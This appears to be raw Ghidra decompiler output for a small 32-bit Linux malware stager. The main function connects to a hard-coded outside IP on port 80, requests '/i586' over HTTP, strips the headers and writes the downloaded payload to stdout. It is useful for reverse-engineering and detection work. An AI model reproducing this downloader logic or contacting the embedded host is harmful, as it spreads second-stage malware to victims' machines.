/*
 * Decompiled by Ghidra 11.4.3
 * Program: stager_x86.elf
 * Arch: x86:LE:32:default
 */

// ---------------------------------------------------------
// Function: FUN_080480b4 @ 080480b4
// ---------------------------------------------------------

uint FUN_080480b4(byte param_1,byte param_2,byte param_3,byte param_4)

{
  return (uint)param_3 << 0x10 | (uint)param_4 << 0x18 | ((uint)param_2 << 0x10) >> 8 |
         (uint)param_1;
}


// ---------------------------------------------------------
// Function: FUN_080480f4 @ 080480f4
// ---------------------------------------------------------

void FUN_080480f4(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 local_10;
  undefined4 local_c;
  undefined4 local_8;
  
  local_10 = param_1;
  local_c = param_2;
  local_8 = param_3;
  FUN_08048248(0x66,3,&local_10);
  return;
}


// ---------------------------------------------------------
// Function: FUN_0804811b @ 0804811b
// ---------------------------------------------------------

void FUN_0804811b(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  FUN_08048248(4,param_1,param_2,param_3);
  return;
}


// ---------------------------------------------------------
// Function: FUN_08048133 @ 08048133
// ---------------------------------------------------------

void FUN_08048133(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  FUN_08048248(3,param_1,param_2,param_3);
  return;
}


// ---------------------------------------------------------
// Function: FUN_0804814b @ 0804814b
// ---------------------------------------------------------

void FUN_0804814b(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 local_10;
  undefined4 local_c;
  undefined4 local_8;
  
  local_10 = param_1;
  local_c = param_2;
  local_8 = param_3;
  FUN_08048248(0x66,1,&local_10);
  return;
}


// ---------------------------------------------------------
// Function: FUN_08048172 @ 08048172
// ---------------------------------------------------------

void FUN_08048172(void)

{
  char cVar1;
  undefined4 uVar2;
  uint uVar3;
  undefined4 extraout_ECX;
  undefined4 uVar4;
  undefined4 extraout_ECX_00;
  char *pcVar5;
  int iVar6;
  uint uVar7;
  undefined8 uVar8;
  undefined1 local_124 [256];
  undefined2 local_24;
  undefined2 local_22;
  undefined4 local_20;
  char local_11;
  
  pcVar5 = "i586";
  iVar6 = 0;
  while (cVar1 = *pcVar5, pcVar5 = pcVar5 + 1, cVar1 != '\0') {
    iVar6 = iVar6 + 1;
  }
  local_24 = 2;
  local_22 = 0x5000;
  local_20 = FUN_080480b4(0x52,0x27,0x9b,0xa9);
  uVar2 = FUN_0804814b(2,1,0);
  FUN_080480f4(uVar2,&local_24,0x10);
  uVar7 = 0;
  uVar3 = FUN_0804811b(uVar2,"GET /i586 HTTP/1.0\r\n\r\n",iVar6 + 0x12);
  do {
    iVar6 = FUN_08048133(uVar2,&local_11,1,uVar3);
    if (iVar6 != 1) break;
    uVar3 = (uint)local_11;
    uVar7 = uVar7 << 8 | uVar3;
  } while (uVar7 != 0xd0a0d0a);
  uVar4 = extraout_ECX;
  while( true ) {
    uVar8 = FUN_08048133(uVar2,local_124,0x100,uVar4);
    if ((int)uVar8 < 1) break;
    FUN_0804811b(1,local_124,uVar8);
    uVar4 = extraout_ECX_00;
  }
  return;
}


// ---------------------------------------------------------
// Function: entry @ 0804823c
// ---------------------------------------------------------

void processEntry entry(void)

{
  FUN_08048172();
  return;
}


// ---------------------------------------------------------
// Function: FUN_08048248 @ 08048248
// ---------------------------------------------------------

uint FUN_08048248(void)

{
  code *pcVar1;
  uint uVar2;
  int in_GS_OFFSET;
  
  pcVar1 = (code *)swi(0x80);
  uVar2 = (*pcVar1)();
  if (uVar2 < 0xfffff001) {
    return uVar2;
  }
  *(uint *)(in_GS_OFFSET + -8) = -uVar2;
  return 0xffffffff;
}


